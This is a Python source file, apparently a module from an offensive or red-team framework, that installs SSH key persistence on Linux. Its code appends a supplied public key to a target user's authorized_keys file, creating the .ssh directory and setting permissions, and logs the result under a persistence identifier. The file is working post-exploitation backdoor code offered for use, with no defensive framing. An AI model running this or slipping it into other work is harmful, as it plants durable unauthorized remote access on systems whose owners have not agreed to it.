import os
from typing import Optional, Dict, Any
import sys
sys.path.insert(0, '/'.join(__file__.split('/')[:-3]))

try:
    from console_logger import ConsoleLogger, LogLevel
except ImportError:
    ConsoleLogger = None

class PersistenceSSHKey:
    def __init__(self, logger=None):
        self.name = "SSH Key Persistence"
        self.description = "Establish real persistence via SSH authorized_keys manipulation"
        self.target_os = "Linux"
        self.logger = logger or (ConsoleLogger() if ConsoleLogger else None)
        
    def install(self, target_user: str, public_key: str, comment: str = None) -> Dict[str, Any]:
        results = {
            "module": self.name,
            "status": "pending",
            "details": {},
            "persistence_id": None
        }
        
        try:
            if self.logger:
                self.logger.log(f"Installing SSH Key Persistence", LogLevel.WARNING, indent=1)
                self.logger.log(f"Target user: {target_user}", LogLevel.INFO, indent=2)
                if comment:
                    self.logger.log(f"Comment: {comment}", LogLevel.INFO, indent=2)
            
            persistence_result = self._add_ssh_key(target_user, public_key, comment)
            
            if persistence_result:
                results["status"] = "successful"
                results["details"]["persistence_installed"] = True
                results["details"]["target_user"] = target_user
                results["details"]["key_added"] = True
                results["details"]["method"] = "authorized_keys"
                results["details"]["key_fingerprint"] = self._fingerprint_key(public_key)
                results["persistence_id"] = f"ssh_key_{target_user}_{hash(public_key) % 10000}"
                
                if self.logger:
                    self.logger.log(f"SSH key added to authorized_keys", LogLevel.SUCCESS, indent=2)
            else:
                results["status"] = "failed"
                results["details"]["reason"] = "SSH key installation failed"
                if self.logger:
                    self.logger.log(f"Failed to install SSH key", LogLevel.ERROR, indent=2)
            
        except Exception as e:
            results["status"] = "failed"
            results["details"]["error"] = str(e)
            if self.logger:
                self.logger.log(f"Error: {e}", LogLevel.ERROR, indent=2)
        
        return results
    
    def _add_ssh_key(self, target_user: str, public_key: str, comment: str = None) -> bool:
        try:
            home_dir = os.path.expanduser(f"~{target_user}")
            ssh_dir = os.path.join(home_dir, ".ssh")
            auth_keys_file = os.path.join(ssh_dir, "authorized_keys")
            
            if not os.path.exists(ssh_dir):
                os.makedirs(ssh_dir, mode=0o700)
            
            if os.path.exists(auth_keys_file):
                with open(auth_keys_file, 'r') as f:
                    existing_keys = f.read()
                    if public_key in existing_keys:
                        return True
            
            key_entry = public_key
            if comment:
                key_entry += f" # {comment}"
            
            with open(auth_keys_file, 'a') as f:
                f.write(key_entry + "\n")
            
            os.chmod(auth_keys_file, 0o600)
            os.chmod(ssh_dir, 0o700)
            
            return True
        except:
            return False
    
    def _fingerprint_key(self, public_key: str) -> Optional[str]:
        try:
            import hashlib
            import base64
            
            parts = public_key.split()
            if len(parts) >= 2:
                key_data = base64.b64decode(parts[1])
                md5_hash = hashlib.md5(key_data).hexdigest()
                return ':'.join(md5_hash[i:i+2] for i in range(0, len(md5_hash), 2))
        except:
            pass
        return None

persist_module = PersistenceSSHKey()
